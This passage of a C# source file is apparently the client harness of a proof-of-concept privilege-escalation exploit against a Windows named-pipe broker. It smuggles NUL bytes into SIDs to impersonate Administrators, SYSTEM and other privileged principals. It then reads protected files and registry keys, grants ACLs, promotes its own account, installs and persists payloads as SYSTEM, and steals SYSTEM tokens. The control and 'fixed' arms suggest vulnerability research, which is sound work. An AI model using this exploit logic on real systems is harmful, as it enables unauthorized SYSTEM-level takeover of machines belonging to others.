using System.ComponentModel;
using System.IO.Pipes;
using System.Runtime.InteropServices;
using System.Security;
using System.Security.AccessControl;
using System.Security.Principal;
using System.ServiceProcess;
using System.Text;
using System.Text.Json;
using Microsoft.Win32;

namespace Eop416R3;

internal static class Client
{
    private const string AdminToken = "SYNTH-EOP416R3-ADMIN-7b3f";
    private const string SystemToken = "SYNTH-EOP416R3-SYSTEM-2c9d";
    private const string HiddenAdminToken = "SYNTH-EOP416R3-HIDDEN-ADMIN";
    private const string RegToken = "SYNTH-EOP416R3-REG";
    private const string TenantToken = "SYNTH-EOP416R3-TENANT-PUBLIC";

    private static readonly JsonSerializerOptions Opts = new()
    {
        PropertyNamingPolicy = JsonNamingPolicy.CamelCase
    };
    private static readonly StringBuilder Buffer = new();
    private static string _outPath = string.Empty;
    private static string _root = @"C:\eop416r3";
    private static string _train = "11";
    private static string _machineAdminSid = string.Empty;
    private static string _otherSid = string.Empty;
    private static string _label = string.Empty;
    private static string _password = string.Empty;

    public static Task<int> RunAsync(string[] args)
    {
        string mode = args.ElementAtOrDefault(1) ?? "main";
        int rounds = int.Parse(args.ElementAtOrDefault(2) ?? "20");
        string pipeName = args.ElementAtOrDefault(3) ?? "eop416r3";
        _root = args.ElementAtOrDefault(4) ?? @"C:\eop416r3";
        _outPath = args.ElementAtOrDefault(5) ?? string.Empty;
        _train = args.ElementAtOrDefault(6) ?? "11";
        _machineAdminSid = args.ElementAtOrDefault(7) ?? string.Empty;
        _otherSid = args.ElementAtOrDefault(8) ?? string.Empty;
        _label = args.ElementAtOrDefault(9) ?? string.Empty;
        _password = args.ElementAtOrDefault(10) ?? string.Empty;

        try
        {
            using var self = WindowsIdentity.GetCurrent();
            string selfSid = self.User?.Value ?? string.Empty;
            bool selfIsAdmin = new WindowsPrincipal(self).IsInRole(WindowsBuiltInRole.Administrator);
            bool selfIsSystem = selfSid == "S-1-5-18";
            string suffix = "-" + selfSid.Substring(selfSid.LastIndexOf('-') + 1);

            if (mode == "direct")
            {
                // Direct-access controls do not use the broker at all; they must
                // still run (and report denials) while the broker service is stopped.
                RunDirect(self.Name, selfSid, selfIsAdmin, selfIsSystem, rounds);
                Flush();
                return Task.FromResult(0);
            }

            if (mode == "privdirect")
            {
                // Pre-grant control for the privilege arm: what the same account
                // can do before any broker operation grants user rights.
                RunPrivDirect(self.Name, selfSid, selfIsAdmin, rounds);
                Flush();
                return Task.FromResult(0);
            }

            if (mode == "privtest")
            {
                // Post-grant arm: the attacker's own fresh *interactive* logon.
                // UAC strips the high-value privileges from this filtered token.
                RunPrivTest(self.Name, selfSid, selfIsAdmin, selfIsSystem, rounds);
                Flush();
                return Task.FromResult(0);
            }

            if (mode == "privlaunch")
            {
                // Attacker launches its own child with a non-interactive batch
                // token (LogonUser BATCH) so the account's granted privileges
                // are present in an unfiltered token.
                RunPrivLaunch(selfSid, rounds);
                Flush();
                return Task.FromResult(0);
            }

            if (mode == "privbatch")
            {
                RunPrivBatch(self.Name, selfSid, selfIsAdmin, selfIsSystem, rounds);
                Flush();
                return Task.FromResult(0);
            }

            using var pipe = Connect(pipeName);
            using var writer = new StreamWriter(pipe, new UTF8Encoding(false), 4096, leaveOpen: true)
            {
                AutoFlush = true,
                NewLine = "\n"
            };
            using var reader = new StreamReader(pipe, new UTF8Encoding(false), false, 4096, leaveOpen: true);

            switch (mode)
            {
                case "main":
                    RunMain(writer, reader, self.Name, selfSid, suffix, selfIsAdmin, selfIsSystem, rounds);
                    break;
                case "shape":
                    RunShape(writer, reader, selfSid, suffix, rounds);
                    break;
                case "broader":
                    RunBroader(writer, reader, selfSid, suffix, rounds);
                    break;
                case "fixed":
                    RunFixed(writer, reader, selfSid, suffix, rounds);
                    break;
                case "post":
                    RunPost(writer, reader, selfSid, suffix, rounds);
                    break;
                case "domain":
                    RunDomain(writer, reader, selfSid, suffix, rounds, fixedArm: false);
                    break;
                case "domainfixed":
                    RunDomain(writer, reader, selfSid, suffix, rounds, fixedArm: true);
                    break;
                case "privgrant":
                    RunPrivGrant(writer, reader, selfName: self.Name, selfSid, suffix, rounds);
                    break;
                default:
                    Emit("UNKNOWN_MODE " + mode);
                    break;
            }
        }
        catch (Exception ex)
        {
            Emit("FATAL " + ex.GetType().Name + ": " + ex.Message);
        }

        Flush();
        return Task.FromResult(0);
    }

    private static NamedPipeClientStream Connect(string pipeName)
    {
        Exception? last = null;
        for (int i = 0; i < 60; i++)
        {
            var p = new NamedPipeClientStream(".", pipeName, PipeDirection.InOut,
                PipeOptions.Asynchronous, TokenImpersonationLevel.Impersonation);
            try
            {
                p.Connect(1000);
                return p;
            }
            catch (Exception ex)
            {
                last = ex;
                p.Dispose();
                Thread.Sleep(500);
            }
        }
        throw new IOException("pipe connect failed: " + last?.Message);
    }

    private static Response Call(StreamWriter w, StreamReader r, string sid, string op,
        string? payloadPath = null, string? exePath = null, string? svcName = null)
    {
        var req = new Request { CallerSid = sid, Op = op, PayloadPath = payloadPath, ExePath = exePath, SvcName = svcName };
        w.WriteLine(JsonSerializer.Serialize(req, Opts));
        string? line = r.ReadLine();
        if (line == null) throw new IOException("pipe closed");
        return JsonSerializer.Deserialize<Response>(line, Opts) ?? new Response { Ok = false, Reason = "null-response" };
    }

    private static void RunMain(StreamWriter w, StreamReader r, string selfName, string selfSid, string suffix,
        bool selfIsAdmin, bool selfIsSystem, int rounds)
    {
        Emit($"RUNTIME={Environment.Version} RID={RuntimeInformation.RuntimeIdentifier}");
        Emit($"IDENTITY name={selfName} sid={selfSid} isAdmin={selfIsAdmin} isSystem={selfIsSystem} suffix={suffix} machineAdminSid={_machineAdminSid} otherSid={_otherSid}");

        var who = Call(w, r, selfSid, "whoami");
        Emit($"BROKER name={who.BrokerName} runtime={who.BrokerRuntime} isSystem={who.BrokerIsSystem} clientImpersonated={who.ClientName} clientSid={who.ClientSid}");
        var id0 = Call(w, r, selfSid, "id");
        Emit($"BROKER_ID_AFTER_WHOAMI name={id0.BrokerName} runtime={id0.BrokerRuntime} isSystem={id0.BrokerIsSystem}");

        int dAdminFile = 0, dSystemFile = 0, dRegistry = 0, dHidden = 0, dWrite = 0, dSvc = 0;
        for (int i = 0; i < 5; i++)
        {
            if (!CanRead(AdminPath(), AdminToken)) dAdminFile++;
            if (!CanRead(SystemPath(), SystemToken)) dSystemFile++;
            if (!CanReadReg()) dRegistry++;
            if (!CanRead(HiddenPath(), HiddenAdminToken)) dHidden++;
            if (!CanWriteAdminDir()) dWrite++;
            if (!CanStartTarget()) dSvc++;
        }
        Emit($"DIRECT_BEFORE adminFileDenied={dAdminFile}/5 systemFileDenied={dSystemFile}/5 registryDenied={dRegistry}/5 hiddenDenied={dHidden}/5 adminDirWriteDenied={dWrite}/5 serviceStartDenied={dSvc}/5");

        string adminAttack = "S-1-5-32-544\0" + suffix;
        string systemAttack = "S-1-5-18\0" + suffix;
        string machineAttack = _machineAdminSid + "\0" + suffix;
        string payload = Path.Combine(_root, "attacker", "payload-" + _train + ".cmd");
        string marker = Path.Combine(_root, "out", "system-exec-" + _train + ".txt");
        string exePath = Path.Combine(_root, "attacker", "net" + _train, "EopPayload.exe");
        string svcName = "EopEsc416R3Payload" + _train;
        Emit("SUFFIX=" + suffix);

        int cAdminGuard = 0, cAdminRole = 0, cAdminResolved = 0, cAdminRead = 0, cAdminReg = 0, cAdminHidden = 0,
            cAdminSvc = 0, cAdminAclGrant = 0, cAdminPersist = 0, cAdminPromote = 0;
        int cSysGuard = 0, cSysRole = 0, cSysRead = 0;
        int cMachRole = 0, cMachResolved = 0, cMachRead = 0;
        string adminReadDetail = "", svcDetail = "", persistDetail = "", promoteDetail = "", aclDetail = "";

        for (int i = 0; i < rounds; i++)
        {
            var ra = Call(w, r, adminAttack, "role");
            if (ra.Guard == "pass") cAdminGuard++;
            if (ra.Role == "Admin") cAdminRole++;
            if (ra.ResolvedSid == "S-1-5-32-544") cAdminResolved++;
            var ar = Call(w, r, adminAttack, "admin-read");
            if (ar.Ok && ar.Value == AdminToken) cAdminRead++;
            adminReadDetail = ar.Detail ?? "";
            var rr = Call(w, r, adminAttack, "reg-read");
            if (rr.Ok && rr.Value == RegToken) cAdminReg++;
            var hid = Call(w, r, adminAttack, "acl-read");
            if (hid.Ok && hid.Value == HiddenAdminToken) cAdminHidden++;
            aclDetail = hid.Detail ?? "";
            var ag = Call(w, r, adminAttack, "acl-grant");
            if (ag.Ok) cAdminAclGrant++;
            var svc = Call(w, r, adminAttack, "service-control");
            if (svc.Ok) cAdminSvc++;
            svcDetail = svc.ServiceStatus ?? "";
            var pr = Call(w, r, adminAttack, "promote-caller");
            if (pr.Ok) cAdminPromote++;
            promoteDetail = pr.Detail ?? "";

            int before = MarkerCount(marker);
            var ps = Call(w, r, adminAttack, "persist-system", payloadPath: payload);
            int after = MarkerCount(marker);
            if (ps.Ok && ps.Persistence == true && after > before) cAdminPersist++;
            persistDetail = ps.Detail ?? "";

            var rs = Call(w, r, systemAttack, "role");
            if (rs.Guard == "pass") cSysGuard++;
            if (rs.Role == "System") cSysRole++;
            var sr = Call(w, r, systemAttack, "system-read");
            if (sr.Ok && sr.Value == SystemToken) cSysRead++;

            var rm = Call(w, r, machineAttack, "role");
            if (rm.Role == "MachineAdmin") cMachRole++;
            if (rm.ResolvedSid == _machineAdminSid) cMachResolved++;
            var mr = Call(w, r, machineAttack, "admin-read");
            if (mr.Ok && mr.Value == AdminToken) cMachRead++;

            Emit($"MAIN round={i + 1} adminGuard={ra.Guard} adminRole={ra.Role} resolved={ra.ResolvedSid} adminRead={ar.Ok} reg={rr.Ok} hidden={hid.Ok} aclGrant={ag.Ok} serviceControl={svc.Ok} promote={pr.Ok} persist={ps.Ok} systemRole={rs.Role} systemRead={sr.Ok} machineRole={rm.Role}");
        }

        Emit($"COUNTS runtime={Environment.Version} rounds={rounds} adminGuardPass={cAdminGuard} adminRole={cAdminRole} resolvedAdmin={cAdminResolved} adminRead={cAdminRead}/{rounds} regRead={cAdminReg}/{rounds} hiddenRead={cAdminHidden}/{rounds} aclGrant={cAdminAclGrant}/{rounds} serviceControl={cAdminSvc}/{rounds} promote={cAdminPromote}/{rounds} persistSystem={cAdminPersist}/{rounds} systemGuardPass={cSysGuard} systemRole={cSysRole} systemRead={cSysRead}/{rounds} machineAdminRole={cMachRole}/{rounds} machineAdminResolved={cMachResolved}/{rounds} machineAdminRead={cMachRead}/{rounds}");

        string markerText = MarkerText(marker);
        Emit($"SYSTEM_EXEC markerFile={marker} markerLines={MarkerCount(marker)} seesSYSTEM={markerText.Contains("PAYLOAD_NAME=NT AUTHORITY\\SYSTEM")} seesSID18={markerText.Contains("PAYLOAD_SID=S-1-5-18")} seesAdminRole={markerText.Contains("PAYLOAD_IS_ADMIN_ROLE=True")}");

        int grantCallerOk = 0, grantCallerSid = 0;
        for (int i = 0; i < 5; i++)
        {
            var g = Call(w, r, adminAttack, "grant-caller");
            if (g.Ok) grantCallerOk++;
            if (string.Equals(g.ClientSid, selfSid, StringComparison.OrdinalIgnoreCase)) grantCallerSid++;
        }
        Emit($"GRANT_CALLER ok={grantCallerOk}/5 clientSidMatchesSelf={grantCallerSid}/5");

        int aAdmin = 0, aSystem = 0, aHidden = 0, aReg = 0, aWrite = 0;
        for (int i = 0; i < 5; i++)
        {
            if (CanRead(AdminPath(), AdminToken)) aAdmin++;
            if (CanRead(SystemPath(), SystemToken)) aSystem++;
            if (CanRead(HiddenPath(), HiddenAdminToken)) aHidden++;
            if (CanReadReg()) aReg++;
            if (CanWriteAdminDir()) aWrite++;
        }
        Emit($"DIRECT_AFTER adminFileAllowed={aAdmin}/5 systemFileAllowed={aSystem}/5 hiddenAllowed={aHidden}/5 registryAllowed={aReg}/5 adminDirWriteAllowed={aWrite}/5");

        int grantUsersOk = 0;
        for (int i = 0; i < 5; i++)
        {
            var gu = Call(w, r, adminAttack, "grant-users");
            if (gu.Ok) grantUsersOk++;
        }
        Emit($"GRANT_USERS ok={grantUsersOk}/5");

        int installOk = 0, installSys = 0, installAdmin = 0;
        string svcStatus = "", proof = "";
        for (int i = 0; i < 5; i++)
        {
            var isv = Call(w, r, adminAttack, "install-service", exePath: exePath, svcName: svcName);
            if (isv.Ok) installOk++;
            string pt = isv.ProofText ?? "";
            proof = pt;
            if (pt.Contains("PAYLOAD_SID=S-1-5-18")) installSys++;
            if (pt.Contains("PAYLOAD_IS_ADMIN_ROLE=True")) installAdmin++;
            svcStatus = isv.ServiceStatus ?? "";
        }
        Emit($"INSTALL_SERVICE ok={installOk}/5 proofSid18={installSys}/5 proofAdminRole={installAdmin}/5 svc={svcName} status={svcStatus.Replace("\r", " ").Replace("\n", " ")}");
        Emit($"PROOF_SERVICE sample={proof.Replace("\r", " ").Replace("\n", " | ")}");
        Emit($"EVIDENCE adminReadDetail={adminReadDetail} aclDetail={aclDetail} persistDetail={persistDetail} promoteDetail={promoteDetail} svcDetail={svcDetail}");

        // R3: this same pre-promotion process keeps its non-admin token (with the
        // broker-granted SeAssignPrimaryToken/SeIncreaseQuota) while the account
        // is added to Administrators. It can therefore obtain an unfiltered
        // High-IL batch token of the now-admin account and launch the native
        // helper under it; the helper then duplicates a SYSTEM token.
        string tag = _train + "-mainadmin";
        string bdetail = Native.ProbeBatchToken(Environment.UserName, _password);
        Emit($"MAIN_BATCHTOKEN {bdetail}");
        string helperExe = Path.Combine(_root, "bin", "EopBatchNative.exe");
        Emit($"MAIN_HELPER exists={File.Exists(helperExe)} path={helperExe}");
        if (File.Exists(helperExe))
        {
            bool hok = Native.StartBatchLogonProcess(Environment.UserName, _password, helperExe, tag, 60000, out int hpid, out string hdetail);
            Emit($"MAIN_HELPER_LAUNCH ok={hok} pid={hpid} detail={hdetail}");
            if (hpid > 0)
            {
                try
                {
                    using var tk = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("taskkill.exe",
                        "/F /T /PID " + hpid) { CreateNoWindow = true, UseShellExecute = false, RedirectStandardOutput = true, RedirectStandardError = true });
                    if (tk != null) tk.WaitForExit(5000);
                }
                catch { }
            }
            string nb = Path.Combine(_root, "out", $"native-batch-{tag}.txt");
            string ns = Path.Combine(_root, "out", $"native-sys-{tag}.txt");
            if (File.Exists(nb))
            {
                foreach (string line in File.ReadAllLines(nb)) Emit("MAIN_NATIVE_BATCH " + line);
            }
            else
            {
                Emit("MAIN_NATIVE_BATCH_MISSING " + nb);
            }
            if (File.Exists(ns))
            {
                foreach (string line in File.ReadAllLines(ns)) Emit("MAIN_NATIVE_SYS " + line);
            }
            else
            {
                Emit("MAIN_NATIVE_SYS_MISSING " + ns);
            }
        }
    }

    private static void RunShape(StreamWriter w, StreamReader r, string selfSid, string suffix, int rounds)
    {
        string adminAttack = "S-1-5-32-544\0" + suffix;
        const string plainAdmin = "S-1-5-32-544";
        int attackGuard = 0, attackRole = 0, attackResolved = 0, attackRead = 0, plainAdminDeny = 0, legitRole = 0, legitRead = 0;
        for (int i = 0; i < rounds; i++)
        {
            var ra = Call(w, r, adminAttack, "role");
            if (ra.Guard == "pass") attackGuard++;
            if (ra.Role == "Admin") attackRole++;
            if (ra.ResolvedSid == "S-1-5-32-544") attackResolved++;
            var ar = Call(w, r, adminAttack, "admin-read");
            if (ar.Ok && ar.Value == AdminToken) attackRead++;
            var pa = Call(w, r, plainAdmin, "role");
            if (!pa.Ok && pa.Guard == "deny") plainAdminDeny++;
            var lg = Call(w, r, selfSid, "role");
            if (lg.Ok && lg.Role == "Member") legitRole++;
            var lgr = Call(w, r, selfSid, "member-read");
            if (lgr.Ok && lgr.Value == TenantToken) legitRead++;
        }
        Emit($"SHAPE runtime={Environment.Version} label={_label} rounds={rounds} attackGuardPass={attackGuard}/{rounds} attackRoleAdmin={attackRole}/{rounds} attackResolvedAdmin={attackResolved}/{rounds} attackAdminRead={attackRead}/{rounds} plainAdminDenied={plainAdminDeny}/{rounds} legitRoleMember={legitRole}/{rounds} legitMemberRead={legitRead}/{rounds}");
    }

    private static void RunBroader(StreamWriter w, StreamReader r, string selfSid, string suffix, int rounds)
    {
        (string sid, string role)[] targets =
        {
            ("S-1-5-18", "System"),
            ("S-1-5-19", "LocalService"),
            ("S-1-5-20", "NetworkService"),
            ("S-1-5-32-544", "Admin"),
            ("S-1-5-32-547", "PowerUsers"),
            ("S-1-5-32-548", "AccountOperators"),
            ("S-1-5-32-549", "ServerOperators"),
            ("S-1-5-32-550", "PrintOperators"),
            ("S-1-5-32-551", "BackupOperators"),
            ("S-1-5-32-555", "RemoteDesktopUsers"),
            ("S-1-16-12288", "HighLabel"),
            ("S-1-16-16384", "SystemLabel"),
            ("S-1-5-80-956008885-3418522649-1831038044-1853292631-2271478464", "TrustedInstaller"),
            ("S-1-5-80-0", "AllServices"),
            (_machineAdminSid, "MachineAdmin")
        };
        Emit($"BROADER runtime={Environment.Version} rounds={rounds} suffix={suffix} targets={targets.Length}");
        foreach (var (sid, expected) in targets)
        {
            if (string.IsNullOrEmpty(sid)) continue;
            string attack = sid + "\0" + suffix;
            int guard = 0, resolved = 0, role = 0, bareDenied = 0, readOk = 0;
            for (int i = 0; i < rounds; i++)
            {
                var ra = Call(w, r, attack, "role");
                if (ra.Guard == "pass") guard++;
                if (ra.ResolvedSid == sid) resolved++;
                if (ra.Role == expected) role++;
                var rb = Call(w, r, sid, "role");
                if (!rb.Ok && rb.Guard == "deny") bareDenied++;
                if (expected == "System")
                {
                    var sr = Call(w, r, attack, "system-read");
                    if (sr.Ok && sr.Value == SystemToken) readOk++;
                }
                else if (expected == "Admin" || expected == "MachineAdmin")
                {
                    var ar = Call(w, r, attack, "admin-read");
                    if (ar.Ok && ar.Value == AdminToken) readOk++;
                }
            }
            string privilegedRead = expected == "System" || expected == "Admin" || expected == "MachineAdmin"
                ? $"privilegedRead={readOk}/{rounds}"
                : "privilegedRead=n/a";
            Emit($"BROADER target={sid} expected={expected} guardPass={guard}/{rounds} resolved={resolved}/{rounds} roleMatch={role}/{rounds} bareDenied={bareDenied}/{rounds} {privilegedRead}");
        }
        int legitRole = 0, legitRead = 0;
        for (int i = 0; i < rounds; i++)
        {
            var lg = Call(w, r, selfSid, "role");
            if (lg.Ok && lg.Role == "Member") legitRole++;
            var lgr = Call(w, r, selfSid, "member-read");
            if (lgr.Ok && lgr.Value == TenantToken) legitRead++;
        }
        Emit($"BROADER_LEGIT legitRoleMember={legitRole}/{rounds} legitMemberRead={legitRead}/{rounds}");
    }

    private static void RunFixed(StreamWriter w, StreamReader r, string selfSid, string suffix, int rounds)
    {
        string adminAttack = "S-1-5-32-544\0" + suffix;
        string machineAttack = _machineAdminSid + "\0" + suffix;
        const string plainAdmin = "S-1-5-32-544";
        int attackDenied = 0, readDenied = 0, plainDenied = 0, machineDenied = 0, legitRole = 0, legitRead = 0;
        for (int i = 0; i < rounds; i++)
        {
            var ra = Call(w, r, adminAttack, "role");
            if (!ra.Ok && ra.Guard == "deny") attackDenied++;
            var ar = Call(w, r, adminAttack, "admin-read");
            if (!ar.Ok) readDenied++;
            var pa = Call(w, r, plainAdmin, "role");
            if (!pa.Ok) plainDenied++;
            var ma = Call(w, r, machineAttack, "role");
            if (!ma.Ok) machineDenied++;
            var lg = Call(w, r, selfSid, "role");
            if (lg.Ok && lg.Role == "Member") legitRole++;
            var lgr = Call(w, r, selfSid, "member-read");
            if (lgr.Ok && lgr.Value == TenantToken) legitRead++;
        }
        Emit($"FIXED runtime={Environment.Version} label={_label} rounds={rounds} attackGuardDenied={attackDenied}/{rounds} attackAdminReadDenied={readDenied}/{rounds} plainAdminDenied={plainDenied}/{rounds} machineAdminAttackDenied={machineDenied}/{rounds} legitRoleMember={legitRole}/{rounds} legitMemberRead={legitRead}/{rounds}");
    }

    private static void RunDirect(string selfName, string selfSid, bool selfIsAdmin, bool selfIsSystem, int rounds)
    {
        Emit($"RUNTIME={Environment.Version} RID={RuntimeInformation.RuntimeIdentifier}");
        Emit($"IDENTITY name={selfName} sid={selfSid} isAdmin={selfIsAdmin} isSystem={selfIsSystem}");
        int a = 0, s = 0, h = 0, reg = 0, wr = 0, svc = 0;
        for (int i = 0; i < rounds; i++)
        {
            if (CanRead(AdminPath(), AdminToken)) a++;
            if (CanRead(SystemPath(), SystemToken)) s++;
            if (CanRead(HiddenPath(), HiddenAdminToken)) h++;
            if (CanReadReg()) reg++;
            if (CanWriteAdminDir()) wr++;
            if (CanStartTarget()) svc++;
        }
        Emit($"DIRECT name={selfName} sid={selfSid} rounds={rounds} adminFileAllowed={a}/{rounds} systemFileAllowed={s}/{rounds} hiddenAllowed={h}/{rounds} registryAllowed={reg}/{rounds} adminDirWriteAllowed={wr}/{rounds} serviceStartAllowed={svc}/{rounds}");
    }

    private static void RunPost(StreamWriter w, StreamReader r, string selfSid, string suffix, int rounds)
    {
        string adminAttack = "S-1-5-32-544\0" + suffix;
        string systemAttack = "S-1-5-18\0" + suffix;
        int a = 0, s = 0, h = 0, reg = 0, wr = 0, guard = 0, role = 0, read = 0, sg = 0, sr = 0;
        for (int i = 0; i < rounds; i++)
        {
            if (CanRead(AdminPath(), AdminToken)) a++;
            if (CanRead(SystemPath(), SystemToken)) s++;
            if (CanRead(HiddenPath(), HiddenAdminToken)) h++;
            if (CanReadReg()) reg++;
            if (CanWriteAdminDir()) wr++;
            var ra = Call(w, r, adminAttack, "role");
            if (ra.Guard == "pass") guard++;
            if (ra.Role == "Admin") role++;
            var ar = Call(w, r, adminAttack, "admin-read");
            if (ar.Ok && ar.Value == AdminToken) read++;
            var rs = Call(w, r, systemAttack, "role");
            if (rs.Role == "System") sg++;
            var sread = Call(w, r, systemAttack, "system-read");
            if (sread.Ok && sread.Value == SystemToken) sr++;
        }
        Emit($"POST runtime={Environment.Version} rounds={rounds} directAdminFile={a}/{rounds} directSystemFile={s}/{rounds} directHidden={h}/{rounds} directRegistry={reg}/{rounds} directAdminDirWrite={wr}/{rounds} adminGuardPass={guard}/{rounds} adminRole={role}/{rounds} adminRead={read}/{rounds} systemRole={sg}/{rounds} systemRead={sr}/{rounds}");
    }

    private static string PayloadExe() =>
        Path.Combine(_root, "attacker", "net" + _train, "EopPayload.exe");

    private static void RunDomain(StreamWriter w, StreamReader r, string selfSid, string suffix, int rounds, bool fixedArm)
    {
        string machineAttack = _machineAdminSid + "\0" + suffix;
        string wellKnownAttack = "S-1-5-32-544\0" + suffix;
        int guard = 0, role = 0, resolved = 0, read = 0, reg = 0, bareAdminDenied = 0,
            wkDenied = 0, legitRole = 0, legitRead = 0, attackDenied = 0, readDenied = 0;
        for (int i = 0; i < rounds; i++)
        {
            var ra = Call(w, r, machineAttack, "role");
            if (ra.Guard == "pass") guard++;
            if (ra.Role == "MachineAdmin") role++;
            if (ra.ResolvedSid == _machineAdminSid) resolved++;
            if (!ra.Ok && ra.Guard == "deny") attackDenied++;
            var ar = Call(w, r, machineAttack, "admin-read");
            if (ar.Ok && ar.Value == AdminToken) read++;
            if (!ar.Ok) readDenied++;
            var rr = Call(w, r, machineAttack, "reg-read");
            if (rr.Ok && rr.Value == RegToken) reg++;
            var ba = Call(w, r, _machineAdminSid, "role");
            if (!ba.Ok && ba.Guard == "deny") bareAdminDenied++;
            var wk = Call(w, r, wellKnownAttack, "role");
            if (!wk.Ok && wk.Guard == "deny") wkDenied++;
            var lg = Call(w, r, selfSid, "role");
            if (lg.Ok && lg.Role == "Member") legitRole++;
            var lgr = Call(w, r, selfSid, "member-read");
            if (lgr.Ok && lgr.Value == TenantToken) legitRead++;
        }
        if (fixedArm)
        {
            Emit($"DOMAINFIXED runtime={Environment.Version} label={_label} rounds={rounds} attackGuardDenied={attackDenied}/{rounds} attackAdminReadDenied={readDenied}/{rounds} bareMachineAdminDenied={bareAdminDenied}/{rounds} wellKnownAttackDenied={wkDenied}/{rounds} legitRoleMember={legitRole}/{rounds} legitMemberRead={legitRead}/{rounds}");
        }
        else
        {
            Emit($"DOMAIN runtime={Environment.Version} rounds={rounds} attackGuardPass={guard}/{rounds} attackRoleMachineAdmin={role}/{rounds} attackResolvedMachineAdmin={resolved}/{rounds} attackAdminRead={read}/{rounds} attackRegRead={reg}/{rounds} bareMachineAdminDenied={bareAdminDenied}/{rounds} wellKnownAttackDenied={wkDenied}/{rounds} legitRoleMember={legitRole}/{rounds} legitMemberRead={legitRead}/{rounds}");
        }
    }

    private static void RunPrivGrant(StreamWriter w, StreamReader r, string selfName, string selfSid, string suffix, int rounds)
    {
        string machineAttack = _machineAdminSid + "\0" + suffix;
        Emit($"PRIVGRANT runtime={Environment.Version} identity={selfName} sid={selfSid} suffix={suffix}");
        int guard = 0, role = 0, granted = 0, matches = 0, rightsCount = 0;
        string detail = string.Empty;
        for (int i = 0; i < rounds; i++)
        {
            var resp = Call(w, r, machineAttack, "grant-privileges");
            if (resp.Guard == "pass") guard++;
            if (resp.Role == "MachineAdmin") role++;
            if (resp.Ok) granted++;
            if (string.Equals(resp.ClientSid, selfSid, StringComparison.OrdinalIgnoreCase)) matches++;
            if (resp.Rights != null) rightsCount = resp.Rights.Length;
            detail = resp.Detail ?? string.Empty;
        }
        Emit($"PRIVGRANT_COUNTS rounds={rounds} guardPass={guard}/{rounds} roleMachineAdmin={role}/{rounds} granted={granted}/{rounds} clientSidMatchesSelf={matches}/{rounds} rights={rightsCount} detail={detail}");
    }

    private static void RunPrivDirect(string selfName, string selfSid, bool selfIsAdmin, int rounds)
    {
        Emit($"RUNTIME={Environment.Version} RID={RuntimeInformation.RuntimeIdentifier}");
        Emit($"IDENTITY name={selfName} sid={selfSid} isAdmin={selfIsAdmin} isSystem=false");
        Emit($"PRIVDIRECT_TOKENS debug={Native.HasPrivilege("SeDebugPrivilege")} backup={Native.HasPrivilege("SeBackupPrivilege")} restore={Native.HasPrivilege("SeRestorePrivilege")} impersonate={Native.HasPrivilege("SeImpersonatePrivilege")} assignPrimary={Native.HasPrivilege("SeAssignPrimaryTokenPrivilege")}");
        int backupDenied = 0, normalDenied = 0, adminDenied = 0, stealDenied = 0, steals = 0;
        for (int i = 0; i < rounds; i++)
        {
            if (!Native.ReadFileBackup(SystemPath(), out string bc, out _)) backupDenied++;
            if (!CanRead(SystemPath(), SystemToken)) normalDenied++;
            if (!CanRead(AdminPath(), AdminToken)) adminDenied++;
            string marker = Path.Combine(_root, "out", $"privpre-{_train}-{i}.txt");
            string sys = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), $"eop416r3-pre-{_train}-{i}.txt");
            bool stolen = Native.StartAsSystem(PayloadExe(), "run \"" + marker + "\" \"" + sys + "\"", out _, out _, out _);
            if (stolen) steals++;
            if (!stolen) stealDenied++;
        }
        Emit($"PRIVDIRECT name={selfName} sid={selfSid} rounds={rounds} backupReadDenied={backupDenied}/{rounds} aclReadDenied={normalDenied}/{rounds} adminFileDenied={adminDenied}/{rounds} tokenTheftDenied={stealDenied}/{rounds} tokenTheftAllowed={steals}/{rounds}");
    }

    private static void RunPrivTest(string selfName, string selfSid, bool selfIsAdmin, bool selfIsSystem, int rounds)
    {
        RunPrivEffects("PRIVTEST", "privsysmark", "priv", selfName, selfSid, selfIsAdmin, selfIsSystem, rounds);
    }

    private static void RunPrivBatch(string selfName, string selfSid, bool selfIsAdmin, bool selfIsSystem, int rounds)
    {
        RunPrivEffects("PRIVBATCH", "batchsysmark", "batch", selfName, selfSid, selfIsAdmin, selfIsSystem, rounds);
    }

    private static void RunPrivEffects(string phase, string markerPrefix, string sysPrefix,
        string selfName, string selfSid, bool selfIsAdmin, bool selfIsSystem, int rounds)
    {
        Emit($"RUNTIME={Environment.Version} RID={RuntimeInformation.RuntimeIdentifier}");
        Emit($"IDENTITY name={selfName} sid={selfSid} isAdmin={selfIsAdmin} isSystem={selfIsSystem} phase={phase}");
        var enabled = new System.Collections.Generic.List<string>();
        foreach (string priv in Native.PrivilegeRights)
        {
            bool held = Native.HasPrivilege(priv);
            bool en = Native.EnablePrivilege(priv);
            enabled.Add(priv + ":held=" + held + ":enabled=" + en);
        }
        Emit($"PRIVTOKENS phase={phase} " + string.Join(" ", enabled));

        int backupRead = 0, backupWrite = 0, normalDenied = 0, theftOk = 0;
        string method = "none";
        string detail = string.Empty;
        for (int i = 0; i < rounds; i++)
        {
            string content1;
            if (Native.ReadFileBackup(SystemPath(), out content1, out _) && content1 == SystemToken) backupRead++;

            string writePath = Path.Combine(_root, "protected", "admin-only", $"priv-write-{_train}-{i}.txt");
            if (Native.WriteFileBackup(writePath, "SYNTH-EOP416R3-PRIV-WRITE-" + _train + "-" + i, out _)) backupWrite++;

            if (!CanRead(SystemPath(), SystemToken)) normalDenied++;

            string marker = Path.Combine(_root, "out", $"{markerPrefix}-{_train}-{i}.txt");
            string sys = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System),
                $"eop416r3-{sysPrefix}-sys-{_train}.txt");
            bool started = Native.StartAsSystem(PayloadExe(), "run \"" + marker + "\" \"" + sys + "\"", out int pid, out string m, out string d);
            if (started)
            {
                method = m;
                detail = d;
                for (int k = 0; k < 100; k++)
                {
                    string text = MarkerText(marker);
                    if (text.Contains("PAYLOAD_SID=S-1-5-18", StringComparison.Ordinal)) break;
                    Thread.Sleep(100);
                }
                string markerText = MarkerText(marker);
                if (markerText.Contains("PAYLOAD_NAME=NT AUTHORITY\\SYSTEM", StringComparison.Ordinal) &&
                    markerText.Contains("PAYLOAD_SID=S-1-5-18", StringComparison.Ordinal))
                {
                    theftOk++;
                }
            }
        }
        Emit($"{phase}_COUNTS runtime={Environment.Version} rounds={rounds} backupRead={backupRead}/{rounds} backupWrite={backupWrite}/{rounds} normalAclReadDenied={normalDenied}/{rounds} tokenTheft={theftOk}/{rounds} method={method}");
